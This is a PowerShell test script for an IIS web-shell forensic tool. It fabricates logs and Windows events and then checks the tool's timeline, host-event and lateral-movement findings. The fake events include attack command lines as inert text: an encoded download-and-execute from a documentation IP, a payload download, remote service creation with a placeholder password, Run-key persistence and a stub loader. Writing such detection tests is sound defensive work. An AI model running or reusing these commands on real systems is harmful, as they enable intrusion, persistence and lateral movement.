# Builds made-up evidence, runs NemesIIS_Hunter.ps1 on it, and checks the results. Windows PowerShell 5.1.
#   .\Test-NemesIIS_Hunter.ps1 [an .evtx file] [Hayabusa folder] [folder with MFTECmd.exe and AmcacheParser.exe]
# The last two run the real tools. Attack commands in here are only text: nothing of them is ever started.
# All IP addresses are documentation addresses. Antivirus can still complain about the text.
$ErrorActionPreference = 'Stop'
$tool = Join-Path (Split-Path $PSScriptRoot) 'NemesIIS_Hunter.ps1'
if (-not (Test-Path -LiteralPath $tool)) { $tool = Join-Path $PSScriptRoot 'NemesIIS_Hunter.ps1' }   # run from a copy on the Desktop
if (-not (Test-Path -LiteralPath $tool)) { throw "NemesIIS_Hunter.ps1 not found next to or above this script. Looked in: $(Split-Path $PSScriptRoot) and $PSScriptRoot" }
$root = Join-Path ([IO.Path]::GetTempPath()) ('nh_' + [guid]::NewGuid().ToString('N').Substring(0, 8))
$script:fail = 0
function Check($Name, $Got, $Want) {
    if ("$Got" -eq "$Want") { "  PASS  $Name" } else { $script:fail++; "  FAIL  $Name : got [$Got], want [$Want]" }
}
. (Join-Path $PSScriptRoot 'Lib\NemesIIS-Helpers.ps1')
$T0 = $script:LabT0
function New-Case($n) { $d = Join-Path $root $n; [void][IO.Directory]::CreateDirectory("$d\c"); [void][IO.Directory]::CreateDirectory("$d\l"); $d }
function Run($d, [hashtable]$more = @{}) {
    $more = $more.Clone(); foreach ($x in @('EventScan', 'Lightweight'), @('HayabusaPath', 'none'), @('FileSystemPath', 'none')) { if (-not $more.ContainsKey($x[0])) { $more[$x[0]] = $x[1] } }
    $src = @{ CompiledPath = "$d\c"; OutputDir = "$d\out" }; if (-not $more.ContainsKey('NoIisLogs')) { $src.IisLogPath = "$d\l" }
    if ($more.ContainsKey('NoEventLogs')) { $more.Remove('EventScan') }
    & $tool @src @more *> "$root\console.txt"
    $o = @{ Text = [IO.File]::ReadAllText("$d\out\Summary.txt") }
    foreach ($x in 'Timeline', 'Unmatched_Requests', 'All_Compiled_Files', 'Host_Events', 'Hayabusa_Alerts', 'Attackers', 'File_History', 'MITRE_Techniques', 'Lateral_Movement') {
        $o[$x] = @(if (-not (Test-Path -LiteralPath "$d\out\$x.csv") -or [IO.File]::ReadAllText("$d\out\$x.csv") -like 'No results*') { @() } else { @(Import-Csv -LiteralPath "$d\out\$x.csv") })
    }
    $o
}

# 45 made-up events: compiled time, type, output file
$events = @'
14:40:34 M;14:40:38 C;14:40:40 R of063;14:40:46 C;14:40:48 R o425d;14:41:04 C;14:41:06 R o679d;14:41:14 C;14:41:16 R ob584
15:07:28 C;15:07:30 R o1aa9;15:07:32 R o1aa9;15:07:40 C;15:07:42 R o4c59;15:07:42 R o4c59;15:07:50 C;15:07:52 R o5974;15:08:24 C;15:08:26 R o4c38
15:09:40 C;15:09:42 R of0f2;15:09:48 C;15:09:50 R o293f;15:09:58 C;15:10:00 R oecd3;15:10:08 C;15:10:08 R o01cf;15:10:14 C;15:10:16 R of82b
15:10:20 C;15:10:22 R o67a0;15:10:28 C;15:10:28 R o3e57;15:11:44 C;15:11:44 R o2a42;15:11:52 C;15:11:54 R o0173;15:12:00 C;15:12:02 R o9701
15:12:06 C;15:12:08 R o75c8;15:12:40 C;15:12:46 R o4470;15:12:46 R o4470;15:12:48 R o4470
'@ -split '[;\r\n]+' | Where-Object { $_ }

function Build-Replica($d, $shiftHours, $withId) {
    $log = @($hdr, (LogLine $T0.AddHours(9) '/app/(S(abcdefghijklmnop))/login.aspx'), (LogLine $T0.AddHours(9) ('/search/' + ('a' * 300))))
    $truth = @{}; $i = 0
    foreach ($e in $events) {
        $i++; $a = $e -split ' '; $t = $T0.Add([timespan]$a[0]); $id = '{0:x8}' -f (0x1a2b3c00 + $i * 7919)
        $name = 'default.aspx.{0:x8}.compiled' -f (0x900000 - $i)          # names sort opposite to time
        Add-Compiled $d $name (Code $a[1] "$($a[2]).txt") $(if ($withId) { $id }) $t.AddHours($shiftHours)
        $log += LogLine $t.AddSeconds(1) ("/" + $(if ($withId) { "'$id" } else { 'x' }) + $tail)
        $truth[$name] = $id
    }
    [IO.File]::WriteAllLines("$d\l\u_ex261120.log", [string[]]$log)
    $truth
}

'Replica of the 45 events'
$d = New-Case 'replica'; $truth = Build-Replica $d 0 $true; $r = Run $d; $t = $r.Timeline
Check 'files in timeline' $t.Count 45
Check 'all exact' @($t | ? { $_.Match -eq 'Exact' }).Count 45
Check 'every file has its true request' @($t | ? { $truth[(Split-Path $_.CompiledFile -Leaf)] -eq $_.RequestId }).Count 45
Check 'requests used once' @($t | Select-Object -Expand RequestId -Unique).Count 45
Check 'columns not wanted are gone, empty one hidden' "$(@($t[0].PSObject.Properties.Name | ? { $_ -in 'SHA256', 'IisLine', 'EventRecordId', 'ExtraLogFields' }).Count) $($r.All_Compiled_Files[0].SHA256.Length)" '0 64'
Check 'commands / reads / checks' "$(@($t|?{$_.Action -eq 'COMMAND'}).Count)/$(@($t|?{$_.Action -eq 'FILE READ'}).Count)/$(@($t|?{$_.Action -eq 'CHECK'}).Count)" '20/24/1'
Check 'same-second command comes before read' "$($t[25].Action),$($t[26].Action)" 'COMMAND,FILE READ'
Check 'header name extracted' $t[1].Details "Runs cmd, arguments from Headers 'X-C'"
Check 'file name extracted' $t[2].Details 'Reads of063.txt (temp folder)'
Check 'session and long URLs not flagged' $r.Unmatched_Requests.Count 0
Check '2-second rounding not mentioned when all matches are exact' ($r.Text -match '2 seconds|rounded') False
Check 'payload not cut' ($t[2].Payload -match 'r\.End$') True

'File clock 2 hours off'
$d = New-Case 'tz'; $null = Build-Replica $d 2 $true; $r = Run $d
Check 'all exact' @($r.Timeline | ? { $_.Match -eq 'Exact' }).Count 45
Check 'offset measured' ($r.Text -match 'offset\s+: -7200 ') True
Check 'compiled time corrected' $r.Timeline[0].CompiledTimeUtc '2026-11-20 14:40:34'

'No IDs: time fallback'
$d = New-Case 'noid'; $null = Build-Replica $d 0 $false; $n = 0; [IO.File]::WriteAllLines("$d\l\u_ex261120.log", [string[]]@([IO.File]::ReadAllLines("$d\l\u_ex261120.log") | % { $n++; $_ -replace ' python ', " py$n " })); $r = Run $d
Check 'none called exact' @($r.Timeline | ? { $_.Match -eq 'Exact' }).Count 0
$used = @($r.Timeline | ? { $_.UserAgent } | % { $_.UserAgent })
Check 'no request used twice' "$($used.Count -gt 30) $(@($used | Select-Object -Unique).Count - $used.Count)" 'True 0'
Check 'crowded events are Ambiguous' @($r.Timeline | ? { $_.CompiledTimeUtc -like '*15:12:46' })[0].Match 'Ambiguous'

'Edge cases'
$d = New-Case 'edge [1]'; $t1 = $T0.AddHours(10)
Add-Compiled $d 'default.aspx.a.compiled' (Code 'C') 'aaaa1111' $t1
Add-Compiled $d 'default.aspx.b.compiled' (Code 'C') 'bbbb2222' $t1.AddDays(4)
Add-Compiled $d 'default.aspx.e.compiled' (Code 'C') '' $t1.AddHours(3)
Add-Compiled $d 'other.aspx.c.compiled' "System.IO.File.WriteAllText(${lq}C:\inetpub\wwwroot\s.aspx${rq},x)`r`ny=1" 'cccc3333' $t1.AddMinutes(5)
[IO.File]::WriteAllText("$d\c\home.aspx.d.compiled", '<?xml version="1.0"?><preserve resultType="3" virtualPath="/home.aspx" />')
[IO.File]::WriteAllLines("$d\l\x.log", [string[]]@($hdr,
    (LogLine $t1 "/'aaaa1111$tail"), (LogLine $t1.AddSeconds(30) "/'aaaa1111$tail"), (LogLine $t1.AddSeconds(40) "/'dddd4444$tail" 404),
    (LogLine $t1.AddHours(3).AddSeconds(1) "/x$tail"),
    '#Fields: date time c-ip cs-method cs-uri-stem sc-status X-Forwarded-For',
    "2026-11-20 10:05:00 198.51.100.99 GET /%27cccc3333$tail 500 192.0.2.44", "2026-11-20 10:06:00 198.51.100.99 GET /$tail"))
$r = Run $d; $by = @{}; $r.Timeline | ? { $_.CompiledFile } | % { $by[(Split-Path $_.CompiledFile -Leaf)] = $_ }
Check 'file days later gets no IP' "$($by['default.aspx.b.compiled'].Match)|$($by['default.aspx.b.compiled'].SourceIP)" 'None|'
Check 'lone file and request are Probable' $by['default.aspx.e.compiled'].Match 'Probable'
Check 'mid-file header change' "$($by['other.aspx.c.compiled'].SourceIP) $($by['other.aspx.c.compiled'].Status)" '198.51.100.99 500'
Check 'extra fields kept' $by['other.aspx.c.compiled'].ExtraLogFields 'X-Forwarded-For=192.0.2.44'
Check 'other page, multi-line, file write' "$($by['other.aspx.c.compiled'].Action): $($by['other.aspx.c.compiled'].Details)" 'FILE WRITE: Writes C:\inetpub\wwwroot\s.aspx'
Check 'normal page not flagged' $by.ContainsKey('home.aspx.d.compiled') False
Check 'normal page still listed' $r.All_Compiled_Files.Count 5
Check 'repeat, failed and damaged requests listed' (@($r.Unmatched_Requests | % { "$($_.Status):$($_.Note)" }) -join ';') '200:Repeat of a matched request;404:No .compiled file found;:No .compiled file found'
Check 'damaged line warned' ($r.Text -match 'wrong number of columns') True

'Host header field from cs-host'
$d = New-Case 'hostfield'
Add-Compiled $d 'default.aspx.h.compiled' (Code 'C') 'eeee5555' $t1
[IO.File]::WriteAllLines("$d\l\h.log", [string[]]@(
    '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) cs-host sc-status sc-substatus sc-win32-status time-taken',
    "2026-11-20 10:05:00 10.0.0.5 GET /'eeee5555$tail - 80 - 203.0.113.10 python - elhawamdeya.com 200 0 0 15"))
$r = Run $d
Check 'Host field kept from cs-host' $r.Timeline[0].Host 'elhawamdeya.com'

'Lateral movement correlation'
function EvC($chan, $id, $time, $comp, $fields) {
    $script:rec++
    $data = @($fields.Keys | % { "<Data Name='$_'>$([Security.SecurityElement]::Escape($fields[$_]))</Data>" }) -join ''
    "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='x'/><EventID>$id</EventID><TimeCreated SystemTime='2026-11-20T$($time)0000Z'/><EventRecordID>$($script:rec)</EventRecordID><Execution ProcessID='4' ThreadID='1'/><Channel>$chan</Channel><Computer>$comp</Computer></System><EventData>$data</EventData></Event>"
}
$d = New-Case 'lateral'; $t = At '10:00:00'; [void][IO.Directory]::CreateDirectory("$d\e")
Add-Compiled $d 'default.aspx.lat.compiled' (Code 'C') 'ffff7777' $t
[IO.File]::WriteAllLines("$d\l\u_ex.log", [string[]]@($hdr, (LogLine $t "/'ffff7777$tail" 200)))
$script:rec = 100
$latCmd = 'cmd /c net use \\FILE01\IPC$ /user:FILE01\Administrator ExamplePass & sc \\FILE01 create UpdSvc binPath= "cmd /c whoami > C:\Windows\Temp\s.txt" & sc \\FILE01 start UpdSvc'
$latSec = @(
    (P4688 (At '10:00:03').ToString('HH:mm:ss.fff') '0x200' 'cmd.exe' '0x50' $w3 $latCmd)
    (EvC 'Security' 4624 '10:00:10.000' 'FILE01' ([ordered]@{ LogonType = '3'; TargetUserName = 'Administrator'; TargetDomainName = 'FILE01'; IpAddress = '203.0.113.10'; WorkstationName = 'WEB01'; AuthenticationPackageName = 'NTLM'; ProcessName = '-' }))
    (EvC 'Security' 4624 '10:00:11.000' 'FILE01' ([ordered]@{ LogonType = '3'; TargetUserName = 'ANONYMOUS LOGON'; TargetDomainName = 'NT AUTHORITY'; IpAddress = '203.0.113.10'; WorkstationName = 'WEB01'; AuthenticationPackageName = 'NTLM'; ProcessName = '-' }))
    (EvC 'Security' 4688 '10:00:16.000' 'FILE01' ([ordered]@{ SubjectUserName = 'FILE01$'; SubjectDomainName = 'WORKGROUP'; NewProcessId = '0x300'; NewProcessName = 'C:\Windows\System32\cmd.exe'; ProcessId = '0x100'; CommandLine = 'cmd /c whoami > C:\Windows\Temp\s.txt'; ParentProcessName = 'C:\Windows\System32\services.exe' }))
    (EvC 'Security' 4688 '10:00:17.000' 'FILE01' ([ordered]@{ SubjectUserName = 'FILE01$'; SubjectDomainName = 'WORKGROUP'; NewProcessId = '0x301'; NewProcessName = 'C:\Windows\System32\notepad.exe'; ProcessId = '0x100'; CommandLine = 'notepad.exe C:\a.txt'; ParentProcessName = 'C:\Windows\System32\services.exe' })))
[IO.File]::WriteAllText("$d\e\Security.xml", "<Events>$($latSec -join '')</Events>")
[IO.File]::WriteAllText("$d\e\System.xml", "<Events>$(EvC 'System' 7045 '10:00:15.000' 'FILE01' ([ordered]@{ ServiceName = 'UpdSvc'; ImagePath = 'cmd /c whoami > C:\Windows\Temp\s.txt'; AccountName = 'LocalSystem'; StartType = 'demand start'; ServiceType = 'user mode service' }))</Events>")
$r = Run $d @{ EventLogPath = "$d\e"; EventScan = 'Aggressive' }
$lmAll = @($r.Lateral_Movement | ? { $_.TargetHost -eq 'FILE01' })
$lm = @($lmAll | ? { $_.Phase -ne 'Remote service command' })
Check 'lateral movement rows' "$($lmAll.Count)/$(@($lm | ? { $_.Phase -eq 'Remote logon (type 3)' }).Count)/$(@($lm | ? { $_.Phase -eq 'Service installed' }).Count)/$(@($lm | ? { $_.Phase -eq 'Remote process' }).Count)" '4/1/1/1'
$logon = @($lm | ? { $_.Phase -eq 'Remote logon (type 3)' })[0]
Check 'lateral movement linked to attacker' "$($logon.SourceHost)/$($logon.AttackerIPs)/$($logon.Account)/$($logon.TargetHost)/$($logon.EventId)" 'WEB1/203.0.113.10/FILE01\Administrator/FILE01/4624'
Check 'lateral ignores anonymous and unrelated process' "$(@($lm | ? { $_.Account -like '*ANONYMOUS*' }).Count)/$(@($lm | ? { $_.Process -like '*notepad*' }).Count)" '0/0'
Check 'lateral service row' "$(@($lm | ? { $_.Phase -eq 'Service installed' })[0].EventId)/$(@($lm | ? { $_.Phase -eq 'Service installed' })[0].Account)" '7045/LocalSystem'
Check 'lateral summary line' ($r.Text -match 'Lateral movement\s+:\s+4 row\(s\): FILE01 4') True

'No IIS hits, and nothing at all'
$d = New-Case 'nolog'; Add-Compiled $d 'default.aspx.a.compiled' (Code 'C') 'aaaa1111' $t1
Check 'file still reported' (Run $d).Timeline.Count 1
$d = New-Case 'empty'; $said = (& $tool -CompiledPath "$d\c" -OutputDir "$d\out" -HayabusaPath none -FileSystemPath none -EventScan None *>&1 | Out-String); Check 'empty run stops with a clear message' "$(Test-Path "$d\out") $($said -match 'No attack was found')" 'False True'
& $tool -CompiledPath "`"$d\c`"" -IisLogPath "$d\l" -OutputDir "$d\c\out" *> $null
Check 'refuses to write into evidence' @(Get-ChildItem -LiteralPath "$d\c").Count 0

'Event logs (made-up events in XML form)'
$d = New-Case 'events'; $null = Build-Replica $d 0 $true; [void][IO.Directory]::CreateDirectory("$d\e")
$script:rec = 0
$net4 = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319'; $vbc = "$net4\vbc.exe"; $vbLine = "`"$vbc`" /noconfig  @`"$net4\Temporary ASP.NET Files\root\ab12cd34\ef56ab78\abcd1234.cmdline`""
$sys32 = 'C:\Windows\System32'; $w3 = "$sys32\inetsrv\w3wp.exe"; $sm = 'Microsoft-Windows-Sysmon/Operational'
$sec = @(
    P4688 '14:40:38.500' '0x100' 'cmd.exe' '0x50' $w3 'cmd /c whoami > C:\Windows\Temp\of063.txt'
    P4688 '14:40:38.600' '0x104' 'whoami.exe' '0x100' "$sys32\cmd.exe" 'whoami'
    P4688 '14:40:38.200' '0x0f0' $vbc '0x50' $w3 $vbLine
    P4688 '14:41:04.500' '0x108' 'cmd.exe' '0x50' $w3 'cmd /c net user'
    P4688 '14:50:00.000' '0x100' 'cmd.exe' '0x999' "$sys32\explorer.exe" 'cmd'
    P4688 '14:50:01.000' '0x10c' 'ipconfig.exe' '0x100' "$sys32\cmd.exe" 'ipconfig'
    P4688 '20:00:00.000' '0x200' 'cmd.exe' '0x50' $w3 'cmd /c late'
    Ev 'Security' 1102 '23:30:00.000' ([ordered]@{ SubjectUserName = 'bob' })
    Ev 'Security' 4624 '14:45:00.000' ([ordered]@{ IpAddress = '203.0.113.10' })
    Ev 'Security' 4624 '14:45:01.000' ([ordered]@{ IpAddress = '120.0.113.100' })
    Ev 'Security' 4720 '15:30:00.000' ([ordered]@{ TargetUserName = 'evil' }))
$smon = @(
    Ev $sm 11 '14:40:46.700' ([ordered]@{ Image = "$sys32\cmd.exe"; ProcessGuid = '{9}'; TargetFilename = 'C:\Windows\Temp\o425d.txt' })
    Ev $sm 3 '14:40:47.000' ([ordered]@{ Image = $w3; ProcessGuid = '{1}'; SourceIp = '203.0.113.10'; DestinationIp = '10.0.0.5' })
    Ev $sm 3 '14:40:47.100' ([ordered]@{ Image = $w3; ProcessGuid = '{1}'; SourceIp = '203.0.113.1'; DestinationIp = '10.0.0.5' }))
[IO.File]::WriteAllText("$d\e\Security.xml", "<Events>$($sec -join '')</Events>")
[IO.File]::WriteAllText("$d\e\Microsoft-Windows-Sysmon%4Operational.xml", "<Events>$($smon -join '')</Events>")
$r = Run $d @{ EventLogPath = "$d\e" }; $h = $r.Host_Events
Check 'timeline keeps all web rows' @($r.Timeline | ? { $_.Source -eq 'WEB' }).Count 45
Check 'host rows: no helper, repeat or inbound request' (@($r.Timeline | ? { $_.Source -eq 'HOST' } | % { "$($_.Action): $($_.Details)" }) -join '; ') 'HOST COMMAND: cmd /c whoami > C:\Windows\Temp\of063.txt; HOST FILE CREATED: cmd.exe : C:\Windows\Temp\o425d.txt; HOST COMMAND: cmd /c net user; LOG CLEARED: Log: Security'
Check 'lightweight findings in time order' (@($h | % { "$($_.Finding)" }) -join '; ') 'WEB HELPER PROCESS; WEB COMMAND; WEB COMMAND; KNOWN OUTPUT FILE; ATTACKER IP; WEB COMMAND; KNOWN TOOL, NOT FROM WEB SERVER; LOG CLEARED'
Check 'command recovered' $h[1].CommandLine 'cmd /c whoami > C:\Windows\Temp\of063.txt'
Check 'linked by output file' "$($h[1].LinkedTo), $($h[1].LinkedBy)" 'FILE READ at 2026-11-20 14:40:41, File name (of063.txt)'
Check 'grandchild found, linked by time' "$($h[2].CommandLine): $($h[2].LinkedTo), $($h[2].LinkedBy)" 'whoami: COMMAND at 2026-11-20 14:40:39, Closest time'
Check 'reused process ID not blamed on web server' @($h | ? { $_.CommandLine -eq 'ipconfig' }).Count 0
$r = Run $d @{ EventLogPath = "$d\e"; EventScan = 'Aggressive' }; $h = $r.Host_Events
Check 'aggressive adds IP logon, new user, later command' "$(@($h|?{$_.Finding -eq 'ATTACKER IP'}).Count)/$(@($h|?{$_.Finding -eq 'USER CREATED'}).Count)/$(@($h|?{$_.CommandLine -eq 'cmd /c late'}).Count)" '2/1/1'
$null = Run $d @{ EventLogPath = "$d\e"; Format = 'JSON' }
Check 'JSON output' "$(@((Get-Content -Raw "$d\out\Timeline.json" | ConvertFrom-Json) | % { $_ }).Count)/$(@((Get-Content -Raw "$d\out\Host_Events.json" | ConvertFrom-Json) | % { $_ }).Count)" '49/8'

'Host events in the timeline'
$d = New-Case 'merge'; $null = Build-Replica $d 0 $true; [void][IO.Directory]::CreateDirectory("$d\e")
$app = 'IIS APPPOOL\DefaultAppPool'; $sys = 'NT AUTHORITY\SYSTEM'; $ps = "$sys32\WindowsPowerShell\v1.0\powershell.exe"; $pot = 'C:\Windows\Temp\svchost.exe'
$pso = 'Microsoft-Windows-PowerShell/Operational'
$enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('IEX((new-object net.webclient).downloadstring("http://203.0.113.10:80/stage"))'))
$c1 = 'cmd.exe /c (chcp 65001>nul & C:\Windows\Temp\svchost.exe -cmd "whoami") > %TEMP%\o293f.txt 2>&1'; $c2 = "cmd.exe /c (chcp 65001>nul & $pot -cmd `"powershell.exe -nop -enc $enc`") > %TEMP%\o4470.txt 2>&1"
$iwr = 'Invoke-WebRequest -Uri http://203.0.113.10/stage -OutFile C:\x.exe'; $c3 = "cmd.exe /c (chcp 65001>nul & powershell -c `"$iwr`") > %TEMP%\o0173.txt 2>&1"
$loader = 'function func_get_proc_address { Param ($a) return 1 } function func_get_delegate_type { Param ($b) }'
$x = @(
    S1 '15:09:49.138' 10 "$sys32\cmd.exe" $c1 $app 1 $w3 'w3wp.exe -ap x' $app
    S1 '15:09:49.173' 11 "$sys32\chcp.com" 'chcp  65001 ' $app 10 "$sys32\cmd.exe" $c1 $app
    S1 '15:09:49.182' 12 $pot "$pot  -cmd `"whoami`"" $app 10 "$sys32\cmd.exe" $c1 $app
    S1 '15:09:49.433' 13 "$sys32\whoami.exe" 'whoami' $sys 12 $pot "$pot  -cmd `"whoami`"" $app
    Ev $sm 5 '15:09:49.469' ([ordered]@{ ProcessGuid = '{13}'; ProcessId = '13'; Image = "$sys32\whoami.exe"; User = $sys })
    S1 '15:11:52.581' 20 "$sys32\cmd.exe" $c3 $app 1 $w3 'w3wp.exe -ap x' $app
    S1 '15:11:52.625' 21 $ps "powershell  -c `"$iwr`"" $app 20 "$sys32\cmd.exe" $c3 $app
    Ev 'Windows PowerShell' 600 '15:11:52.760' ([ordered]@{ Data3 = "HostApplication=powershell -c $iwr" })
    Ev $pso 4104 '15:11:52.790' ([ordered]@{ MessageNumber = '1'; MessageTotal = '1'; ScriptBlockText = $iwr }) 21
    Ev $pso 4100 '15:11:53.024' ([ordered]@{ ContextInfo = "Host Application = powershell -c $iwr"; Payload = "Error Message = Access to the path 'C:\x.exe' is denied. Fully Qualified Error ID = System.UnauthorizedAccessException" }) 21
    Ev $sm 5 '15:11:53.133' ([ordered]@{ ProcessGuid = '{21}'; ProcessId = '21'; Image = $ps; User = $app })
    Ev $pso 4104 '15:12:10.000' ([ordered]@{ MessageNumber = '1'; MessageTotal = '1'; ScriptBlockText = 'Get-Admin-Report' }) 21
    S1 '15:12:41.516' 30 "$sys32\cmd.exe" $c2 $app 1 $w3 'w3wp.exe -ap x' $app
    S1 '15:12:41.561' 31 $pot "$pot  -cmd `"powershell.exe -nop -enc $enc`"" $app 30 "$sys32\cmd.exe" $c2 $app
    S1 '15:12:41.708' 32 $ps "powershell.exe -nop -enc $enc" $sys 31 $pot 'x' $app
    Ev $pso 4104 '15:12:42.083' ([ordered]@{ MessageNumber = '1'; MessageTotal = '1'; ScriptBlockText = 'IEX((new-object net.webclient).downloadstring("http://203.0.113.10:80/stage"))' }) 32
    Ev $pso 4104 '15:12:42.313' ([ordered]@{ MessageNumber = '1'; MessageTotal = '2'; ScriptBlockText = $loader }) 32
    Ev $pso 4104 '15:12:42.313' ([ordered]@{ MessageNumber = '2'; MessageTotal = '2'; ScriptBlockText = 'AAAA' }) 32
    Ev $pso 4104 '15:12:45.323' ([ordered]@{ MessageNumber = '1'; MessageTotal = '1'; ScriptBlockText = 'function func_get_proc_address { Param ($a) return 1 }' }) 32
    S1 '15:14:16.230' 40 "$sys32\cmd.exe" 'cmd.exe /C reg add "HKLM\Run" /v WindowsUpdate /f' $sys 32 $ps 'x' $sys
    S1 '15:14:16.270' 41 "$sys32\reg.exe" 'reg  add "HKLM\Run" /v WindowsUpdate /f' $sys 40 "$sys32\cmd.exe" 'cmd.exe /C reg add "HKLM\Run" /v WindowsUpdate /f' $sys
    Ev 'Microsoft-Windows-Windows Defender/Operational' 5007 '14:43:45.905' ([ordered]@{ 'New Value' = 'HKLM\SOFTWARE\Microsoft\Windows Defender\UX Configuration\ToastOrSsoTrigger = 0x1' })
    Ev 'Microsoft-Windows-Windows Defender/Operational' 5007 '15:13:00.000' ([ordered]@{ 'New Value' = 'HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\x = 0x0' }))
[IO.File]::WriteAllText("$d\e\all.xml", "<Events>$($x -join '')</Events>")
$r = Run $d @{ EventLogPath = "$d\e"; EventScan = 'Aggressive' }; $t = @($r.Timeline | ? { $_.Source -eq 'HOST' })
Check 'one row per action' (@($t | % { $_.Action }) -join '; ') 'HOST COMMAND; HOST COMMAND, RAISED TO SYSTEM; HOST COMMAND; POWERSHELL ERROR; HOST COMMAND; HOST COMMAND, RAISED TO SYSTEM; HOST SCRIPT; DEFENDER; HOST COMMAND'
Check 'failed download explained' $t[3].Details "Access to the path 'C:\x.exe' is denied."
Check 'encoded command decoded' ($t[5].Details -like '*decoded: IEX((new-object net.webclient)*') True
Check 'loader recognised, parts counted' ($t[6].Details -like '`[Looks like a Cobalt Strike loader`] `[2 parts`]*') True
Check 'user shown' $t[1].User $sys
Check 'web rows stay in log order' ((@($r.Timeline | ? { $_.Source -eq 'WEB' } | % { $_.IisTimeUtc }) -join ',') -eq (@($r.Timeline | ? { $_.Source -eq 'WEB' } | % { $_.IisTimeUtc } | Sort-Object) -join ',')) True
Check 'unrelated script left out of timeline, kept in Host_Events' "$(@($t | ? { $_.Details -match 'Admin-Report' }).Count)/$(@($r.Host_Events | ? { $_.CommandLine -eq 'Get-Admin-Report' }).Count)" '0/1'

'Timeline window, steps and alerts'
$d = New-Case 'steps'; $null = Build-Replica $d 0 $true; [void][IO.Directory]::CreateDirectory("$d\e")
$log = "$d\l\u_ex261120.log"; $lines = [Collections.Generic.List[string]][IO.File]::ReadAllLines($log)
$lines.Insert(3, (LogLine $T0.AddHours(14) '/login.aspx')); [IO.File]::WriteAllLines($log, $lines)
$fw = 'cmd.exe /c (chcp 65001>nul & powershell -c "Get-NetFirewallProfile | Select Name") > %TEMP%\o1aa9.txt 2>&1'; $hn = 'cmd.exe /c (chcp 65001>nul & hostname) > %TEMP%\o01cf.txt 2>&1'
$temp = 'C:\Windows\Temp\B1B2C3D4-1111-4222-8333-444455556666\DismHost.exe'
$script:rec = 5000
$x = @(
    Ev 'System' 104 '14:33:09.100' ([ordered]@{ SubjectDomainName = 'DEMO1'; SubjectUserName = 'Administrator'; Channel = 'System' })
    S1 '14:20:00.000' 5 "$sys32\cmd.exe" 'cmd.exe /c early' $app 1 $w3 'w3wp.exe -ap x' $app
    S1 '15:07:28.200' 9 $vbc $vbLine $app 1 $w3 'w3wp.exe -ap x' $app
    S1 '15:07:28.400' 10 "$sys32\cmd.exe" $fw $app 1 $w3 'w3wp.exe -ap x' $app
    S1 '15:10:08.050' 20 "$sys32\cmd.exe" $hn $app 1 $w3 'w3wp.exe -ap x' $app
    S1 '15:10:08.100' 21 "$sys32\HOSTNAME.EXE" 'hostname' $app 20 "$sys32\cmd.exe" $hn $app
    S1 '15:12:41.516' 30 "$sys32\cmd.exe" $c2 $app 1 $w3 'w3wp.exe -ap x' $app
    S1 '15:12:41.708' 32 $ps "powershell.exe -nop -enc $enc" $sys 30 "$sys32\cmd.exe" $c2 $app
    S1 '15:14:16.230' 40 "$sys32\cmd.exe" 'cmd.exe /C reg add "HKLM\Run" /v WindowsUpdate /f' $sys 32 $ps 'x' $sys
    Ev $sm 8 '15:14:20.000' ([ordered]@{ SourceProcessGuid = '{32}'; SourceImage = $ps; SourceUser = $sys; TargetImage = "$sys32\lsass.exe" })
    Ev $pso 4104 '15:14:58.000' ([ordered]@{ MessageNumber = '1'; MessageTotal = '1'; ScriptBlockText = "# Localized`t05/08/2021 01:19 AM (GMT)`t303:7.0.30723`tArchiveResources.psd1`n# Localized ArchiveResources.psd1`nConvertFrom-StringData @'`nx=y`n'@" }) 32
    S1 '15:22:46.100' 50 "$sys32\Dism.exe" 'dism /Online /Add-Package' $sys 40 "$sys32\cmd.exe" 'x' $sys
    S1 '15:22:46.500' 51 $temp "$temp {C1C2C3C4-5555-4666-8777-888899990000}" $sys 50 "$sys32\Dism.exe" 'dism /Online /Add-Package' $sys
    S1 '15:30:00.000' 60 'C:\Tools\viewer.exe' 'viewer of063.txt' 'DEMO1\Administrator' 61 'C:\Windows\explorer.exe' 'explorer' 'DEMO1\Administrator')
[IO.File]::WriteAllText("$d\e\all.xml", "<Events>$($x -join '')</Events>")
$hb = @('Timestamp,RuleTitle,Level,Computer,Channel,EventID,RecordID,Details,MitreTags,RuleFile,EvtxFile'
    '2026-11-20T14:33:09.1Z,System Log Cleared,high,WEB1,System,104,5001,x,,a.yml,s'
    '2026-11-20T15:10:08.1Z,Hostname Run,medium,WEB1,Sysmon,1,5006,x,T1082,b.yml,s'
    '2026-11-20 18:14:16.230 +01:00,Run Key Added,high,WEB1,Sysmon,1,5009,x,,c.yml,s'
    '2026-11-20T15:14:16.23Z,Run Key Added,high,WEB1,Sysmon,1,5009,x,,c.yml,s'
    '2026-11-20T15:14:16.23Z,Just Info,informational,WEB1,Sysmon,1,5009,x,,c.yml,s'
    '2026-11-20T15:20:00Z,Odd Service,high,WEB1,System,7045,77,one,,d.yml,s'
    '2026-11-20T15:21:00Z,Odd Service,high,WEB1,System,7045,78,two,,d.yml,s'
    '2026-11-20T15:21:00Z,Other Computer,medium,WEB2,Sysmon,1,5009,x,,e.yml,s'
    '2026-11-20 15:21:00,No Zone,high,WEB1,System,7045,79,x,,f.yml,s'
    '2026-11-21T15:21:00Z,Next Day,high,WEB1,System,7045,80,x,,g.yml,s')
[IO.File]::WriteAllLines("$d\hb.csv", [string[]]$hb)
$r = Run $d @{ EventLogPath = "$d\e"; EventScan = 'Aggressive'; HayabusaPath = "$d\hb.csv" }; $t = $r.Timeline; $h = @($t | ? { $_.Source -eq 'HOST' })
Check 'starts at the first attack request' "$($t[0].Source) $($t[0].EventTimeUtc)" 'WEB 2026-11-20 14:40:35'
Check 'earlier events counted in the summary' ($r.Text -match 'Before the attack\s+: 2 finding\(s\) not in the Timeline: HOST COMMAND 1, LOG CLEARED 1\. First: 2026-11-20 14:20:00') True
Check 'earlier web server command warned' ($r.Text -match '1 action\(s\) by programs the web server started came BEFORE') True
Check 'earlier events stay in Host_Events' @($r.Host_Events | ? { $_.Finding -eq 'LOG CLEARED' -or $_.CommandLine -eq 'cmd.exe /c early' }).Count 2
Check 'first normal request of the attacker found' ($r.Text -match '203\.0\.113\.10 first seen 2026-11-20 09:00:00 \(u_ex261120\.log line 2\), 3 of 48 requests') True
